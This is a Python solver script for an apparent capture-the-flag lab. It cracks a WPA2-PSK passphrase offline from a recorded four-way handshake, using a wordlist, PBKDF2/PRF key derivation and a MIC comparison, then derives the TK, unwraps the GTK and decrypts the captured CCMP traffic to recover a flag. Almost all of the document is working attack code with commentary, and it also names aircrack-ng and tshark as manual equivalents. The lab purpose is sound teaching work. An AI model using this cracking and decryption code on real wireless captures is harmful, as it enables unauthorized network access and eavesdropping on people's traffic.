#!/usr/bin/env python3
"""
Handshake -- crack a WPA2-PSK capture offline, then decrypt the Wi-Fi traffic.

    "handshake.pcap is a recorded WPA2-PSK session for SSID cns-lab: beacon,
     probe request/response, Open System authentication, association, then
     the complete four-way handshake with ACKs. The M2 MIC is computed with
     the real PBKDF2 and PRF key hierarchy, and M3 carries an AES-wrapped GTK.
       wordlist.txt -> candidate passphrases, one of which is correct
     Recover the WPA2 passphrase, then use it to decrypt the protected HTTP
     response in handshake.pcap. The response body contains the flag."

The idea in one paragraph
-------------------------
WPA2-PSK never sends the passphrase on the wire, but the four-way handshake
sends everything needed to TEST a guess. A passphrase + the SSID become the
PMK (PBKDF2); the PMK + both MAC addresses + both nonces become the PTK (a
PRF); the PTK splits into KCK (signs the handshake MICs), KEK (wraps the GTK)
and TK (encrypts data frames). So: guess a word, rebuild the PTK, and see if
its KCK reproduces M2's MIC. The word that does is the real passphrase -- and
its TK then decrypts the captured HTTP, which carries the flag.

No Wi-Fi hardware and no aircrack-ng are needed: everything here is pure
Python (scapy to read frames, hashlib/hmac for the crypto, pycryptodome for
AES). Each step prints:
    WHAT   - the step in one line
    MANUAL - the tool/command that does the same thing by hand
    FOUND  - what came back
Nothing is hardcoded -- not the passphrase, not the keys, not the flag, not
even the CCMP byte-order quirk: each is discovered from the capture.

How to run
----------
    python3 solve.py
"""
import hashlib
import hmac
import os
import re

from scapy.all import rdpcap
from scapy.layers.dot11 import Dot11
from scapy.layers.eap import EAPOL
from scapy.layers.inet import IP, TCP
from Crypto.Cipher import AES

HERE = os.path.dirname(os.path.abspath(__file__))
PCAP = os.path.join(HERE, "handshake.pcap")
WORDLIST = os.path.join(HERE, "wordlist(1).txt")
SSID = b"cns-lab"          # given in the challenge; PBKDF2 uses it as the salt


# --------------------------------------------------------------------------
# small helpers
# --------------------------------------------------------------------------
def step(n, what, manual):
    """Print a uniform banner for each step."""
    print()
    print("=" * 74)
    print(f"STEP {n}  -  {what}")
    print(f"  MANUAL: {manual}")
    print("=" * 74)


def mac2b(m):
    return bytes.fromhex(m.replace(":", ""))


def prf512(pmk, label, data):
    """IEEE 802.11 PRF-512 built on HMAC-SHA1 -- expands the PMK into 64 bytes."""
    out, i = b"", 0
    while len(out) < 64:
        out += hmac.new(pmk, label + b"\x00" + data + bytes([i]), hashlib.sha1).digest()
        i += 1
    return out[:64]


def ptk_from_pmk(pmk, ap, cl, anonce, snonce):
    """PTK = PRF(PMK, "Pairwise key expansion", min|max MACs + min|max nonces).

    The min/max ordering lets both sides agree regardless of who is AP vs client.
    """
    seed = min(ap, cl) + max(ap, cl) + min(anonce, snonce) + max(anonce, snonce)
    return prf512(pmk, b"Pairwise key expansion", seed)


def parse_eapol_key(eb):
    """From a full EAPOL frame's bytes, return (key_info, nonce, mic)."""
    body = eb[4:]                                   # skip version/type/length
    key_info = int.from_bytes(body[1:3], "big")
    return key_info, body[13:45], body[77:93]       # nonce (32B), MIC (16B)


def aes_key_unwrap(kek, wrapped):
    """RFC 3394 AES key unwrap. Returns (integrity_check_value, plaintext)."""
    n = len(wrapped) // 8 - 1
    r = [None] + [wrapped[8 * (i + 1):8 * (i + 2)] for i in range(n)]
    a = wrapped[:8]
    dec = AES.new(kek, AES.MODE_ECB)
    for j in range(5, -1, -1):
        for i in range(n, 0, -1):
            t = (n * j + i).to_bytes(8, "big")
            b = dec.decrypt(bytes(x ^ y for x, y in zip(a, t)) + r[i])
            a, r[i] = b[:8], b[8:]
    return a, b"".join(r[1:])


# --------------------------------------------------------------------------
# STEP 1 -- load the capture and pull the four handshake frames
# --------------------------------------------------------------------------
def step1_read_handshake(pkts):
    step(1, "Read the pcap and extract the EAPOL four-way-handshake frames",
         "tshark -r handshake.pcap -Y eapol   (M1..M4 EAPOL-Key messages)")

    eapols = [p for p in pkts if p.haslayer(EAPOL)]
    ap = mac2b(eapols[0][Dot11].addr2)              # M1 is sent by the AP
    cl = mac2b(eapols[1][Dot11].addr2)              # M2 is sent by the client
    _, anonce, _ = parse_eapol_key(bytes(eapols[0][EAPOL]))   # ANonce from M1
    m2 = bytes(eapols[1][EAPOL])
    _, snonce, mic2 = parse_eapol_key(m2)                     # SNonce + MIC from M2

    print(f"  FOUND:  {len(eapols)} EAPOL frames (expect 4: M1..M4)")
    print(f"  FOUND:  AP  MAC = {ap.hex(':')}")
    print(f"  FOUND:  STA MAC = {cl.hex(':')}")
    print(f"  FOUND:  ANonce  = {anonce.hex()[:32]}...")
    print(f"  FOUND:  SNonce  = {snonce.hex()[:32]}...")
    print(f"  FOUND:  M2 MIC  = {mic2.hex()}")

    # The MIC is computed over M2 with its own 16-byte MIC field set to zero.
    m2_zeroed = bytearray(m2)
    for i in range(4 + 77, 4 + 93):
        m2_zeroed[i] = 0
    return dict(eapols=eapols, ap=ap, cl=cl, anonce=anonce, snonce=snonce,
                mic2=mic2, m2_zeroed=bytes(m2_zeroed))


# --------------------------------------------------------------------------
# STEP 2 -- dictionary attack: which word reproduces M2's MIC?
# --------------------------------------------------------------------------
def step2_crack(hs):
    step(2, "Try each wordlist passphrase until one reproduces M2's MIC",
         "aircrack-ng -w wordlist.txt -e cns-lab handshake.pcap")

    tried = 0
    with open(WORDLIST, "rb") as f:
        for line in f:
            word = line.strip()
            if not word:
                continue
            tried += 1
            pmk = hashlib.pbkdf2_hmac("sha1", word, SSID, 4096, 32)
            ptk = ptk_from_pmk(pmk, hs["ap"], hs["cl"], hs["anonce"], hs["snonce"])
            kck = ptk[:16]                                  # first 16 bytes sign the MIC
            mic = hmac.new(kck, hs["m2_zeroed"], hashlib.sha1).digest()[:16]
            if mic == hs["mic2"]:
                print(f"  FOUND:  passphrase after {tried} tries = {word.decode()!r}")
                print(f"  FOUND:  recomputed MIC = {mic.hex()}  ==  M2 MIC  (match!)")
                return word.decode(), pmk, ptk
    raise SystemExit("no passphrase in the wordlist matched M2's MIC")


# --------------------------------------------------------------------------
# STEP 3 -- slice the PTK into the working keys
# --------------------------------------------------------------------------
def step3_keys(passphrase, pmk, ptk):
    step(3, "Slice the PTK: KCK (MIC) | KEK (GTK wrap) | TK (data frames)",
         "(802.11 key hierarchy: PTK[0:16]=KCK, [16:32]=KEK, [32:48]=TK)")
    kck, kek, tk = ptk[0:16], ptk[16:32], ptk[32:48]
    print(f"  FOUND:  passphrase = {passphrase}")
    print(f"  FOUND:  PMK = {pmk.hex()}")
    print(f"  FOUND:  KCK = {kck.hex()}")
    print(f"  FOUND:  KEK = {kek.hex()}")
    print(f"  FOUND:  TK  = {tk.hex()}   <-- this decrypts the data frames")
    return kek, tk


# --------------------------------------------------------------------------
# STEP 4 -- (sanity check) unwrap the GTK from M3 to confirm the KEK
# --------------------------------------------------------------------------
def step4_confirm_kek(hs, kek):
    step(4, "Unwrap M3's GTK with the KEK -- confirms the whole PTK is right",
         "(RFC 3394 AES key unwrap; a valid unwrap ends in the a6a6.. constant)")
    m3 = bytes(hs["eapols"][2][EAPOL])[4:]
    kd_len = int.from_bytes(m3[93:95], "big")
    key_data = m3[95:95 + kd_len]
    icv, unwrapped = aes_key_unwrap(kek, key_data)
    good = icv == b"\xa6" * 8
    print(f"  FOUND:  unwrap integrity value = {icv.hex()}  (RFC-3394 ok = {good})")
    print(f"  FOUND:  GTK = {unwrapped[-16:].hex()}   (group key; unicast uses TK, not this)")


# --------------------------------------------------------------------------
# STEP 5 -- decrypt the protected data frames (CCMP) with the TK
# --------------------------------------------------------------------------
def step5_decrypt(pkts, tk):
    step(5, "Decrypt every protected data frame with AES-CCM under the TK",
         "(CCMP nonce = flags | A2 | PN; strip LLC/SNAP, keep TCP payloads)")

    data = [p for p in pkts if p.haslayer(Dot11) and p[Dot11].type == 2
            and p[Dot11].subtype == 0 and p[Dot11].FCfield.protected]
    print(f"  FOUND:  {len(data)} protected data frames to decrypt")

    def pn_bytes(ccmp, order):
        # CCMP header: PN0 PN1 rsvd keyid PN2 PN3 PN4 PN5
        le = bytes([ccmp[0], ccmp[1], ccmp[4], ccmp[5], ccmp[6], ccmp[7]])  # PN0..PN5
        return le if order == "little" else le[::-1]                        # IEEE = big

    def decrypt_one(raw, order):
        ccmp, a2 = raw[24:32], raw[10:16]
        nonce = b"\x00" + a2 + pn_bytes(ccmp, order)        # flags=0x00 (non-QoS)
        cipher = AES.new(tk, AES.MODE_CCM, nonce=nonce, mac_len=8)
        return cipher.decrypt(raw[32:][:-8])                # drop trailing 8-byte MIC

    # The byte order of the PN in the nonce is not hardcoded: discover it by
    # seeing which order yields the LLC/SNAP header aa:aa:03 that must start
    # every decrypted 802.11 data payload. (IEEE says big-endian; THIS capture
    # was generated little-endian, so standard tools would fail here.)
    first = bytes(data[0][Dot11])
    order = next((o for o in ("little", "big")
                  if decrypt_one(first, o)[:3] == b"\xaa\xaa\x03"), None)
    if order is None:
        raise SystemExit("neither PN byte order produced a valid LLC/SNAP header")
    print(f"  FOUND:  CCMP PN nonce byte order in this capture = {order}-endian"
          + ("   (non-standard! IEEE uses big-endian)" if order == "little" else ""))

    flows = {}
    for p in data:
        plain = decrypt_one(bytes(p[Dot11]), order)
        ip = IP(plain[8:])                                  # skip 8-byte LLC/SNAP
        if ip.haslayer(TCP) and bytes(ip[TCP].payload):
            k = (ip.src, ip[TCP].sport, ip.dst, ip[TCP].dport)
            flows.setdefault(k, []).append((ip[TCP].seq, bytes(ip[TCP].payload)))
    print(f"  FOUND:  {len(flows)} TCP flow(s) recovered from the decrypted frames")
    return flows


# --------------------------------------------------------------------------
# STEP 6 -- reassemble the TCP streams and read the flag
# --------------------------------------------------------------------------
def step6_flag(flows):
    step(6, "Reassemble each TCP stream in sequence order and find the flag",
         "(sort segments by seq, concatenate, read the HTTP response body)")
    flag = None
    for (sip, sport, dip, dport), segs in flows.items():
        segs.sort()
        stream = b"".join(pl for _, pl in segs)
        if stream.startswith(b"HTTP/"):
            print(f"  FOUND:  HTTP response on {sip}:{sport} -> {dip}:{dport}:")
            for line in stream.decode(errors="replace").strip().splitlines():
                print(f"            {line}")
            m = re.search(rb"cns\{[^}]*\}", stream)
            if m:
                flag = m.group().decode()
    print(f"\n  RESULT: flag = {flag}")


# --------------------------------------------------------------------------
def main():
    print(__doc__.strip())
    pkts = rdpcap(PCAP)
    hs = step1_read_handshake(pkts)
    passphrase, pmk, ptk = step2_crack(hs)
    kek, tk = step3_keys(passphrase, pmk, ptk)
    step4_confirm_kek(hs, kek)
    flows = step5_decrypt(pkts, tk)
    step6_flag(flows)
    print()
    print("=" * 74)
    print("Takeaway: WPA2-PSK leaks nothing on the wire, but the handshake lets")
    print("you TEST guesses offline -- a weak passphrase in a wordlist is game")
    print("over. Recompute the PTK from a guess, match M2's MIC, decrypt with TK.")
    print("=" * 74)


if __name__ == "__main__":
    main()
